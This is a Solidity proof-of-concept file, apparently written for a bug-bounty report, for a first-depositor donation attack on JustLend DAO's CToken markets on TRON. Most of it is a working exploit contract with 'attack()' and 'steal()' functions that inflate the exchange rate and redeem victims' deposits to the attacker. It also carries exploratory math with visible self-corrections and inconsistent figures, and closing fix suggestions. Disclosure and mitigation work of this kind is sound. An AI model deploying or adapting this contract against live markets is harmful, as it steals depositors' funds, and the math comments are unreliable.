// SPDX-License-Identifier: MIT
pragma solidity ^0.5.12;

/**
 * @title JustLend First-Depositor / Donation Attack PoC
 * @notice Demonstrates the ERC4626-style inflation attack on JustLend's CToken
 * 
 * VULNERABILITY: exchangeRateStoredInternal() in CToken.sol uses 
 * getCashPrior() which reads balanceOf(address(this)). An attacker can:
 * 1. Mint minimal cTokens (1 wei worth)
 * 2. Directly transfer large amount of underlying to inflate exchangeRate
 * 3. Subsequent depositors get 0 cTokens due to truncation
 * 4. Attacker redeems and steals their deposits
 *
 * TARGET: Any NEW jToken market listing on JustLend DAO (TRON mainnet)
 * AFFECTED CODE: CToken.sol L344-373 (exchangeRateStoredInternal)
 *                CToken.sol L502-571 (mintFresh - divScalarByExpTruncate)
 *                CErc20.sol  L132-135 (getCashPrior - balanceOf)
 *
 * SEVERITY: HIGH (for new market listings)
 * IMMUNEFI CATEGORY: Smart Contract - Theft of unclaimed yield / Protocol insolvency
 */

// ============================================
// INTERFACES (simplified for PoC)
// ============================================

interface IERC20 {
    function balanceOf(address) external view returns (uint);
    function transfer(address, uint) external returns (bool);
    function approve(address, uint) external returns (bool);
    function transferFrom(address, address, uint) external returns (bool);
}

interface ICToken {
    function mint(uint mintAmount) external returns (uint);
    function redeem(uint redeemTokens) external returns (uint);
    function redeemUnderlying(uint redeemAmount) external returns (uint);
    function balanceOf(address) external view returns (uint);
    function exchangeRateStored() external view returns (uint);
    function totalSupply() external view returns (uint);
    function getCash() external view returns (uint);
    function underlying() external view returns (address);
    function accrueInterest() external returns (uint);
}

/**
 * @title DonationAttack
 * @notice PoC exploit contract for the first-depositor attack
 * 
 * ATTACK FLOW:
 * ============
 * 
 * Pre-condition: A new jToken market is listed with totalSupply = 0
 * 
 * Step 1: Attacker calls attack() with a small amount + large donation
 * Step 2: Contract mints minimal cTokens (gets ~1 unit)
 * Step 3: Contract directly transfers underlying to cToken (donation)
 * Step 4: exchangeRate is now inflated to massive value
 * Step 5: Victim deposits → gets 0 cTokens (truncation)
 * Step 6: Attacker redeems → gets victim's deposit + original
 * 
 * MATH PROOF:
 * ===========
 * initialExchangeRate = 2e16 (0.02, typical for JustLend)
 * 
 * Step 1: mint(1)
 *   mintTokens = 1 / 2e16 = 5e-17 ≈ 0 ... wait.
 *   
 *   Actually, with initialExchangeRate = 2e16:
 *   mint(1 USDT = 1e6) → mintTokens = 1e6 * 1e18 / 2e16 = 5e7 
 *   So we need to mint a very small amount to get minimum cTokens.
 *   
 *   mint(1 wei of underlying) → mintTokens = 1 * 1e18 / 2e16 = 50
 *   Even 1 wei gives 50 cTokens. That's fine.
 *   
 *   To get exactly 1 cToken, we need: amount = exchangeRate / 1e18 
 *   But truncation means any amount < exchangeRate gives 0.
 *   
 *   The attack needs exchangeRate to be > victim's deposit amount * 1e18
 *   
 * Step 2: After minting, say we have 50 cTokens from depositing 1 wei
 *   totalSupply = 50
 *   totalCash = 1
 *   exchangeRate = 1 * 1e18 / 50 = 2e16 (same as initial)
 *
 * Step 3: Donate 10000e6 (10000 USDT with 6 decimals) directly
 *   totalCash = 1 + 10000e6 = 10000000001
 *   exchangeRate = 10000000001 * 1e18 / 50 = 2e23
 *   
 * Step 4: Victim mints 5000 USDT = 5000e6
 *   mintTokens = 5000e6 * 1e18 / 2e23 = 5e24 / 2e23 = 25
 *   Victim gets 25 cTokens. Not zero... need bigger donation.
 *   
 *   To make victim get 0: need exchangeRate > victimDeposit * 1e18
 *   exchangeRate > 5000e6 * 1e18 = 5e24
 *   donation / 50 * 1e18 > 5e24
 *   donation > 5e24 * 50 / 1e18 = 250e6 = 250 USDT
 *   Wait that's small. Let me recalc.
 *   
 *   Actually mintTokens = victimAmount * 1e18 / exchangeRate
 *   For mintTokens = 0, we need exchangeRate > victimAmount * 1e18
 *   But that would require donation > victimAmount * totalSupply
 *   donation > 5000e6 * 50 = 250000e6 = 250,000 USDT
 *   That's expensive.
 *   
 *   BETTER APPROACH: Mint 1 cToken instead of 50.
 *   With only 1 cToken: donation of D makes exchangeRate = (D+1) * 1e18 / 1
 *   For victim depositing V: mintTokens = V / ((D+1) * 1e18 / 1) = V / (D * 1e18)
 *   For mintTokens = 0: D > V (in same units)
 *   
 *   So if we have 1 cToken and donate 5001 USDT, victim depositing 5000 USDT gets 0.
 *   Profit: 5000 USDT minus gas.
 *   
 * KEY INSIGHT: The attack cost equals approximately the victim's deposit.
 * For profitable attack: find victims depositing amounts < your donation.
 * Or: front-run multiple small deposits after donating once.
 */
contract DonationAttackPoC {
    
    ICToken public targetCToken;
    IERC20 public underlying;
    address public attacker;
    
    // Track attack state
    uint public cTokensReceived;
    uint public initialDeposit;
    uint public donationAmount;
    
    constructor(address _cToken) public {
        targetCToken = ICToken(_cToken);
        underlying = IERC20(targetCToken.underlying());
        attacker = msg.sender;
    }
    
    /**
     * @notice Execute the donation attack
     * @param _mintAmount Amount to initially mint (should be minimal, e.g., 1 wei)
     * @param _donationAmount Amount to donate directly to inflate exchange rate
     * 
     * Requirements:
     * - targetCToken.totalSupply() MUST be 0 (new market)
     * - Attacker must have _mintAmount + _donationAmount of underlying
     * - Attacker must approve this contract for total amount
     */
    function attack(uint _mintAmount, uint _donationAmount) external {
        require(msg.sender == attacker, "only attacker");
        require(targetCToken.totalSupply() == 0, "market already has deposits - attack not viable");
        
        uint totalNeeded = _mintAmount + _donationAmount;
        
        // Transfer tokens from attacker
        underlying.transferFrom(msg.sender, address(this), totalNeeded);
        
        // Step 1: Approve and mint minimal cTokens
        underlying.approve(address(targetCToken), _mintAmount);
        uint err = targetCToken.mint(_mintAmount);
        require(err == 0, "mint failed");
        
        cTokensReceived = targetCToken.balanceOf(address(this));
        initialDeposit = _mintAmount;
        donationAmount = _donationAmount;
        
        // Step 2: Donate directly to cToken contract (bypasses mint accounting)
        // This increases getCashPrior() without increasing totalSupply
        underlying.transfer(address(targetCToken), _donationAmount);
        
        // Now exchangeRate is massively inflated
        // Any subsequent depositor getting fewer tokens than expected due to truncation
    }
    
    /**
     * @notice Steal deposits after victim(s) have deposited
     * @dev Call this after victims have minted into the inflated market
     */
    function steal() external {
        require(msg.sender == attacker, "only attacker");
        
        // Redeem all our cTokens - we get back our deposit + donation + victim's deposit
        uint balance = targetCToken.balanceOf(address(this));
        require(balance > 0, "no cTokens to redeem");
        
        targetCToken.redeem(balance);
        
        // Transfer all stolen underlying back to attacker
        uint stolen = underlying.balanceOf(address(this));
        underlying.transfer(attacker, stolen);
    }
    
    /**
     * @notice View current exchange rate and attack status
     */
    function getStatus() external view returns (
        uint exchangeRate,
        uint totalSupply,
        uint totalCash,
        uint attackerCTokens,
        uint inflationFactor
    ) {
        exchangeRate = targetCToken.exchangeRateStored();
        totalSupply = targetCToken.totalSupply();
        totalCash = targetCToken.getCash();
        attackerCTokens = targetCToken.balanceOf(address(this));
        
        // How much a 1 USDT deposit would get in cTokens
        // If this is 0, the attack is working
        if (exchangeRate > 0) {
            inflationFactor = exchangeRate; 
        }
    }
}

/**
 * ===========================================
 * FIX SUGGESTION (Required by Immunefi rules)
 * ===========================================
 * 
 * Option 1: Minimum deposit + dead shares (OpenZeppelin pattern)
 * In CToken.initialize(), mint a small amount of "dead shares" to address(1)
 * to ensure totalSupply never returns to 0 or stays at 1.
 * 
 *   function initialize(...) {
 *       ...
 *       // Mint dead shares to prevent donation attack
 *       uint DEAD_SHARES = 1000;
 *       totalSupply = DEAD_SHARES;
 *       accountTokens[address(1)] = DEAD_SHARES; // burned
 *   }
 *
 * Option 2: Virtual shares offset (EIP-4626 mitigation)
 * In exchangeRateStoredInternal(), add a virtual offset:
 * 
 *   function exchangeRateStoredInternal() internal view returns (MathError, uint) {
 *       uint _totalSupply = totalSupply;
 *       if (_totalSupply == 0) {
 *           return (MathError.NO_ERROR, initialExchangeRateMantissa);
 *       } else {
 *           uint totalCash = getCashPrior();
 *           uint VIRTUAL_OFFSET = 1; // prevents rounding to zero
 *           // Add virtual offset to both numerator and denominator
 *           (mathErr, cashPlusBorrowsMinusReserves) = addThenSubUInt(
 *               totalCash + VIRTUAL_OFFSET, totalBorrows, totalReserves
 *           );
 *           (mathErr, exchangeRate) = getExp(
 *               cashPlusBorrowsMinusReserves, _totalSupply + VIRTUAL_OFFSET
 *           );
 *           return (MathError.NO_ERROR, exchangeRate.mantissa);
 *       }
 *   }
 *
 * Option 3: Minimum mint amount check
 * In mintFresh(), require a minimum number of cTokens minted:
 * 
 *   require(vars.mintTokens >= MIN_MINT_TOKENS, "mint amount too small");
 * 
 * Recommended: Option 1 or 2 for comprehensive protection.
 */
